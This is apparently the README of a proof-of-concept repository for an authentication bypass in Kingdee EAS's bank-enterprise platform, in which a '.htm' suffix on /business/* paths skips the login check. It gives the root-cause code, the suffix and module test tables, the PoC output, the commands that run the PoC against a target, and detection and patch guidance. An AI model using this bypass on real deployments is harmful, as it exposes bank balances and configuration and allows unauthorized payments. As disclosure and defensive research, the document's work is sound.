# Kingdee-EBG-AuthBypass

金蝶 EAS 银企平台（EBG，`ebservice`）Web 层认证绕过：未登录攻击者只需在业务路径末尾加一个「带点且非 `.jsp`」的后缀（如 `.htm`），即可跳过登录校验，直接调用付款、余额、回单、明细等全部业务接口。本仓库给出**独立复现**的 PoC、反编译级原理分析、后缀矩阵与复现证据。

> **本漏洞由漏洞研究 AGENT VRX 完成复现**：靶场搭建、反编译定位根因、请求形状推导、PoC 编写与证据留存均由 VRX 驱动。

- 影响版本：银企平台 **7.5.0 及以上**（金蝶 EAS / EAS Cloud 的银企平台组件）
- 修复：银企平台模块（GE）安全加固补丁 **PT182962**（2026-12-28 发放）
- 复现版本：7.5 / PT176290（未修复）
- 原理一句话：`LoginInterceptor` 对带点后缀不查 session，`DefaultDispatcher` 路由前又把 `.htm` 剥掉 → `/business/payment.htm` 不查登录却直达付款提交

> 仅限授权范围内的安全测试与研究使用。PoC 的付款请求默认只发一笔 1.23 CNY；本仓库所有复现均在自建靶机上完成。

---

## 目录

- [漏洞信息](#漏洞信息)
- [原理](#原理)
- [影响面](#影响面)
- [复现环境](#复现环境)
- [复现结果](#复现结果)
- [PoC 输出](#poc-输出)
- [使用说明](#使用说明)
- [证据文件](#证据文件)
- [检测与缓解](#检测与缓解)
- [修复](#修复)
- [仓库结构](#仓库结构)
- [参考](#参考)

## 漏洞信息

| 项 | 值 |
|---|---|
| 名称 | 金蝶 EAS / EAS Cloud 银企平台认证绕过 |
| 类型 | 认证绕过 / 未授权访问（权限许可和访问控制问题） |
| 严重程度 | 严重（CVSS 3.1 9.x；AV:N / AC:L / PR:N / UI:N / S:U / C:H / I:H / A:N） |
| 影响版本 | 银企平台 7.5.0 及以上 |
| 修复补丁 | PT182962（银企平台模块 GE，2026-12-28 发放） |
| 前置条件 | **无**。默认配置即可利用；Web 端口可达即可匿名读取全部业务页；付款要真正成功还需平台已配置付款账号/银行插件并导入许可 |
| 利用效果 | ① 未登录读取余额、回单、付款记录、明细、前置机列表等业务页；② 未登录提交付款、联动付款等业务请求；③ 业务数据被篡改、敏感配置泄露 |
| 攻击复杂度 | 低（一个 HTTP 请求，无需凭据 / Cookie / CSRF Token / Referer） |

## 原理

Web 层（`ebservice_web.jar`，自研 MVC）有两个组件对同一个 URI 做了不同理解：

```java
// LoginInterceptor.intercept()  —— 认证拦截器
String uri = request.getRequestURI();
if (!uri.matches(".*/[^\\.]*/?$") && !uri.matches(".*\\.jsp$")) {
    return false;            // 末段「含点」且不以 .jsp 结尾 → 不查 session，直接放行
}
...
User loginUser = (User) request.getSession().getAttribute("login_user");
if (loginUser == null) { response.sendRedirect("/user/"); return true; }   // 未登录 → 302 登录页

// DefaultDispatcher.processRequest()  —— 路由器
uri = uri.replaceAll("(?i)\\.htm$", "");     // 路由前剥掉结尾的 .htm（大小写不敏感）
processor = UriServiceHelper.getInstance(ctx).getRequestProcessor(uri, requestMethod);   // 再匹配 @Servlet/@RequestMapping
```

| 实际请求 | 拦截器看到的 | 路由器路由用的 | 结果 |
|---|---|---|---|
| `GET /business/payment` | 末段无点 → 查 session | `/business/payment` | 未登录 → 302 `/user/` |
| `GET /business/payment.htm` | 末段有点、非 .jsp → **放行** | `/business/payment` | **进入业务方法** |
| `GET /business/payment.jsp` | 以 .jsp 结尾 → 查 session | `/business/payment.jsp`（无映射） | 302 |

第二道门 `PermissionCheckInterceptor` 只保护 URI 含 `/manage/` 或 `/detailinit/` 的管理路径，而所有前台业务入口都挂在 `/business/*` 下，不在其保护范围。被直达的 `PaymentSerlvet.submitPayment` 内部也没有任何身份/会话/Token 的二次校验（表单里的 `tokenKey` 服务端不比对），直接把请求参数组装成 `PayBody` 调后端 `EBService.pay()`。

完整分析（过滤链、三段代码原文、第二道门为何失效、后端许可门、修复推测、检测）见 **[docs/原理分析.md](docs/原理分析.md)**。

## 影响面

### 匿名可读的业务页（无 Cookie `GET /business/<模块>.htm`，实测 13/15 返回 200）

| 模块 | 功能 | 模块 | 功能 |
|---|---|---|---|
| `balance` / `hisBalance` | 余额 / 历史余额 | `detail` | 交易明细 |
| `receipt` | 回单 | `query-pay` | 付款记录查询（含 JSON 接口 `/business/query-pay/query.htm`） |
| `fixedbalance` / `fixeddetail` / `currentfixed` | 定期余额 / 定期明细 / 定活期 | `margindetail` / `marginbalance` | 保证金明细 / 保证金余额 |
| `listAvailableBanks` | 可用银行列表 | `listLogins` | **银行前置机列表**（前置机编号与名称） |
| `query-linkpay` | 联动付款查询 | `payment` / `linkpayment` | 付款 / 联动付款表单页：初始化完成后 GET 返回 500——`payment.htm` 已由日志确认是 `paymentForm` 的「非开发模式」分支（仍已进入业务代码）；`linkpayment.htm` 同为 500，未单独核对日志。POST `/business/payment.htm` 不受影响（已实测） |

### 可被未授权提交的业务请求

- `POST /business/payment.htm` —— 付款提交（`payerAccNo`、`payeeAccNo`、`payeeAccName`、`amount`、`currency`、`subBizType`、`use`、`desc` …），成功响应 `{"status":"success","data":"付款提交成功!"}`
- `POST /business/linkpayment.htm`、`/business/payment/batch.htm`、`/business/linkpayment/batch.htm` —— 联动付款 / 批量付款（同属 `/business/*`，按同一机制**推断**可绕过，未逐个实测）
- 其余 `/business/*` 下的 GET 接口（查询类）同样全部匿名可调

### 攻击者事先不需要知道任何账号

`listLogins.htm`、`listAvailableBanks.htm` 已实测会匿名列出前置机登录与银行配置；余额、明细等页面按功能应含账号信息（未逐页核对），攻击者无需事先掌握任何账号。

## 复现环境

| 角色 | 环境 |
|---|---|
| 靶机 | Windows 10（build 26300），金蝶 BOS 银企平台 **7.5**（`EBGVersion.txt: ebgVersion=7.5`），补丁 **PT176290**（2024-03-29），安装目录 `C:\Kingdee\ebservice705` |
| Web 层 | Tomcat 8.5.37，HTTP **5389**（根上下文 `docBase=../../ebservice_web`）；`ebservice_web.jar` sha256 `a41dcf52…f48be` |
| 后端 | Equinox OSGi + Jetty，**5289**（`/dbservices/*`、`/services/EBService`）；数据库 SQL Server Express（库 `ebg`） |
| 银行插件 | 模拟行 `EBG_SIM`（银企模拟银行），登录配置 `EBG_SIM-1`，付款账号 `6222000000000099` |
| 许可 | **未导入** `license/license.dat`（后端业务执行前的授权门槛，与认证无关） |
| 攻击机 | macOS，Python 3（PoC + tcpdump），与靶机同一网段 |

自建靶场要点：安装后先后端（开始菜单「启动银企服务」）再 Tomcat（「启动客户端」），然后走初始化向导 `/system/ebserver-config/`（数据库 → 本地认证 → 管理员 → 接入方 → 完成），否则正常路径会被导向向导而不是 `/user/`。

## 复现结果

全部请求**不带 Cookie / Referer**。

### 阶段一：后缀矩阵（同一 handler，只改末段）

| 末段 | 登录检查 | 路由 | HTTP | 观察 |
|---|---|---|---|---|
| (无) | 查 | — | 302 → `/user/` | 未登录被挡 |
| `.htm` | 跳过 | 命中 | **200** | 3523 B，「银行前置机列表」页 |
| `.HTM` | 跳过 | 命中 | **200** | `(?i)` 大小写不敏感 |
| `.html` | 跳过 | 未命中 | 404 | 路由器只剥 `\.htm$`，无映射 |
| `.foo` | 跳过 | 未命中 | 404 | 同上 |
| `.jsp` | 查 | — | 302 → `/user/` | 以 .jsp 结尾会查登录 |

### 阶段二：业务面（对照组 = 同路径不加后缀）

| 模块 | 不加后缀 | `.htm` | 页面大小 |
|---|---|---|---|
| payment | 302 → /user/ | 500 | - |
| balance | 302 → /user/ | 200 | 15280 B |
| receipt | 302 → /user/ | 200 | 12127 B |
| query-pay | 302 → /user/ | 200 | 22029 B |
| detail | 302 → /user/ | 200 | 14940 B |
| hisBalance | 302 → /user/ | 200 | 10314 B |
| fixedbalance | 302 → /user/ | 200 | 12088 B |
| fixeddetail | 302 → /user/ | 200 | 12538 B |
| currentfixed | 302 → /user/ | 200 | 13623 B |
| margindetail | 302 → /user/ | 200 | 11102 B |
| marginbalance | 302 → /user/ | 200 | 11085 B |
| listAvailableBanks | 302 → /user/ | 200 | 7313 B |
| listLogins | 302 → /user/ | 200 | 3523 B |
| linkpayment | 302 → /user/ | 500 | - |
| query-linkpay | 302 → /user/ | 200 | 15693 B |

### 阶段三：付款提交

| 路径 | HTTP | 响应 |
|---|---|---|
| `POST /business/payment` | 302 | `Location: /user/`（未登录，未受理） |
| `POST /business/payment.htm` | **200** | `{"statusMsg":"错误信息：未找到许可，请在银企平台WEB控制台license管理中导入许可文件","status":"error"}` |

带 `.htm` 的付款请求穿过登录检查、到达后端 `EBService.pay()` 并通过账号校验，最后停在产品的许可检查（本靶机未导入许可）。在已导入许可的部署上，同一请求返回 `{"status":"success","data":"付款提交成功!"}` 并写入付款表——该分支本靶机未验证。落库复核：付款记录中未找到本次随机标记（与未落库一致）。

## PoC 输出

PowerShell 版在靶机上的真实输出（2026-12-30 00:11；Python 版输出结构相同）：

```
==========================================================================
 金蝶 EAS 银企平台 · 后缀绕过登录校验        补丁 PT182962 修复
==========================================================================
 目标        http://127.0.0.1:5389
 时间        2026-12-30 00:11:55
 会话        不带 Cookie、不带 Referer
 随机标记    2c33afc7a05c
 原理        LoginInterceptor：末段含「.」且非 .jsp 结尾 → 不查 session
             DefaultDispatcher：路由前 strip 掉 (?i)\.htm$ → 对回真实 handler
             ⇒ 业务路径加 .htm：登录检查看不见，路由器却送回业务方法

--------------------------------------------------------------------------
一、后缀矩阵   同一 handler，只改末段（无 Cookie  GET /business/listLogins<末段>）
--------------------------------------------------------------------------
   末段      登录检查    路由      HTTP    观察
   (无)      查          —         302     跳转 /user/，未登录被挡
   .htm      跳过        命中      200     3523 B，拿到「银行前置机列表」页
   .HTM      跳过        命中      200     3523 B，拿到「银行前置机列表」页
   .html     跳过        未命中    404     路由器只剥 .htm$，无映射 → 404
   .foo      跳过        未命中    404     路由器只剥 .htm$，无映射 → 404
   .jsp      查          —         302     跳转 /user/，未登录被挡
   读法：带点非 .jsp 的末段全部跳过了登录检查；其中只有 .htm（忽略大小写）能被路由回业务方法

--------------------------------------------------------------------------
二、业务面   无 Cookie  GET /business/<模块>  对照组 = 同路径不加后缀
--------------------------------------------------------------------------
   模块                  不加后缀        .htm    页面大小
   payment               302 → /user/    500     -
   balance               302 → /user/    200     15280 B
   receipt               302 → /user/    200     12127 B
   query-pay             302 → /user/    200     22029 B
   detail                302 → /user/    200     14940 B
   hisBalance            302 → /user/    200     10314 B
   fixedbalance          302 → /user/    200     12088 B
   fixeddetail           302 → /user/    200     12538 B
   currentfixed          302 → /user/    200     13623 B
   margindetail          302 → /user/    200     11102 B
   marginbalance         302 → /user/    200     11085 B
   listAvailableBanks    302 → /user/    200     7313 B
   listLogins            302 → /user/    200     3523 B
   linkpayment           302 → /user/    500     -
   query-linkpay         302 → /user/    200     15693 B
   匿名可读的业务页：13/15（不加后缀的对照组全部应被弹到 /user/）

--------------------------------------------------------------------------
三、付款提交   无 Cookie  POST，1.23 CNY，随机标记写入 desc 字段
--------------------------------------------------------------------------
   路径                        HTTP    响应
   /business/payment           302     跳转 /user/（未登录，未受理）
   /business/payment.htm       200     {"statusMsg":"错误信息：未找到许可，请在银企平台WEB控制台license管理中导入许可文件","status":"error"}

--------------------------------------------------------------------------
判定
--------------------------------------------------------------------------
   登录校验绕过        成立
   业务页面匿名可读    13/15
   付款请求            已到达后端业务层
                      穿过登录检查 → EBService.pay()，停在许可检查（本靶机未导入 license）；落库复核：付款记录中未找到本次随机标记
```

## 使用说明

脚本输出是一份三段式报告，每一段对应原理的一环，每个格子都是现场打出来的结果：

- **一、后缀矩阵**：同一个 handler 只改末段 `(无) / .htm / .HTM / .html / .foo / .jsp`，演示「哪些后缀跳过了登录检查、哪些还能被路由回业务方法」——两处代码条件的差异。
- **二、业务面**：15 个 `/business/<模块>` 并排「不加后缀 vs `.htm`」，给出匿名可读页面数。
- **三、付款提交**：无 Cookie `POST /business/payment` 与 `/business/payment.htm` 各发一笔（默认 1.23 CNY），随机标记写入 `desc`，再用匿名可读的 `/business/query-pay/query.htm` 做落库复核。
- **判定**：登录校验绕过是否成立、业务页匿名可读数、付款请求走到了哪一层（已提交成功 / 已到达后端业务层并停在哪项检查 / 未复现）。

### Python 版（任意能访问 5389 的主机，Python 3 标准库，无依赖）

```bash
python3 poc/ebg_suffix_auth_bypass.py --target http://<host>:5389
# 可选：--payer-acc <付款账号>   --payee-acc <收款账号>   --amount 1.23   --no-pay（只做一、二段，不发付款）
```

### PowerShell 版（Windows 靶机本地，无需 Python；默认打 `http://127.0.0.1:5389`）

```powershell
powershell -ExecutionPolicy Bypass -File poc\ebg_suffix_auth_bypass.ps1 [http://host:5389] [--no-pay]
```

### 退出码

| 退出码 | 含义 |
|---|---|
| 0 | 登录校验绕过成立（对照组 302 → `/user/` 且 `.htm` 200 拿到业务页） |
| 1 | 未复现（对照组未被拦、或 `.htm` 未进入业务方法、或连不上） |

### 输出解读

- 「登录检查」列由响应推断：302 → `/user/` = 查了；200/404 = 跳过了（404 说明跳过了检查但路由器没剥此后缀）。
- 付款请求的三种判定：`已提交成功`（后端 success）/ `已到达后端业务层`（后端业务错误 JSON，如停在许可或账号校验——认证绕过已经发生）/ `未复现`（仍被弹到登录页）。
- 随机标记 `VRX-<12 位十六进制>` 写在付款 `desc` 字段，用于在付款记录里把本次请求与结果绑定。

## 证据文件

| 文件 | 内容 |
|---|---|
| `evidence/reproduction-evidence.txt` | 靶机复现证据（脱敏）：初始态对照、Tomcat 日志异常栈、配置后端后 200 付款页、初始化后 302 /user/、配账号后的后端业务响应、后缀变体、匿名读付款记录、PoC 完整输出 |
| `evidence/breadth-probe.txt` | `/business/*` 16 条路径 对照 vs `.htm` 并排原始输出 |

所有证据均为 VRX 在自建靶机上采集；请求全部不带 Cookie，会话 ID 已脱敏。

## 检测与缓解

**日志 / 流量特征**

- URI 匹配 `^/(business|paymentDump|notification|proxyLogin)/.*\.[^./]+$` 且不以 `.jsp` 结尾，响应 200，请求无 `JSESSIONID`（或会话为本次新建、从未访问过 `/user/login`）。
- 匿名访问 `/business/listLogins.htm`、`/business/listAvailableBanks.htm`、`/business/balance.htm`、`/business/query-pay/query.htm`。
- `ebservice_web.log` 中出现 `DefaultDispatcher.processRequest` 的 `InvocationTargetException`，且紧邻请求 URI 带点后缀（无许可 / 未配置环境下的 500 同样说明请求已进入业务方法）。

**临时缓解**

- 反向代理 / WAF：拒绝 `/business/` 下末段含「.」且非 `.jsp` 的请求（该目录没有静态资源）。
- 限制 5389 与 5289 端口仅内网可信来源可达；补丁安装前暂停银企直联资金类操作；核查 `T_EBG_PaymentInfo` 等收付款流水是否存在非业务时段、非预期操作人的记录。

## 修复

安装银企平台模块（GE）安全加固补丁 **PT182962**。银企平台是独立部署组件，应单独核查其补丁状态，避免只升级 EAS / EAS Cloud 主产品而遗漏。

修复思路（本仓库未拿到补丁包，属推断）：让认证判断与路由匹配看同一个 URI——在拦截器中先用与路由器相同的规则归一化（剥掉 `(?i)\.htm$`）再判断是否需要登录；或把「末段含点即视为静态资源」改为按目录白名单放行。验证方法：修复版上 `GET /business/listLogins.htm` 应与无后缀一致（302 `/user/`），本仓库 PoC 的「一、后缀矩阵」中 `.htm`/`.HTM` 两行应变为 302。

## 仓库结构

```
poc/ebg_suffix_auth_bypass.py        Python 版 PoC（远程打，中文对齐更好）
poc/ebg_suffix_auth_bypass.ps1       PowerShell 版 PoC（Windows 靶机本地打，无需 Python）
docs/原理分析.md                      反编译级根因、过滤链、影响面、许可门、修复推测、检测建议、方法论
evidence/                            复现证据与后缀矩阵（脱敏）
README.md  LICENSE
```

## 参考

- 金蝶官方通告（影响范围 / 补丁 PT182962）：https://vip.kingdee.com/knowledge/925703975855044352
- 金蝶补丁下载：https://csctools.kingdee.com/

## License

MIT，见 [LICENSE](LICENSE)。许可证仅覆盖本仓库的脚本与文档，不授予任何金蝶软件的权利；`docs/原理分析.md` 中引用的反编译代码片段仅用于安全分析与互操作说明。

## 项目主页

https://github.com/evenomn/Kingdee-EBG-AuthBypass

 issue / PR / 复现反馈请到项目主页。
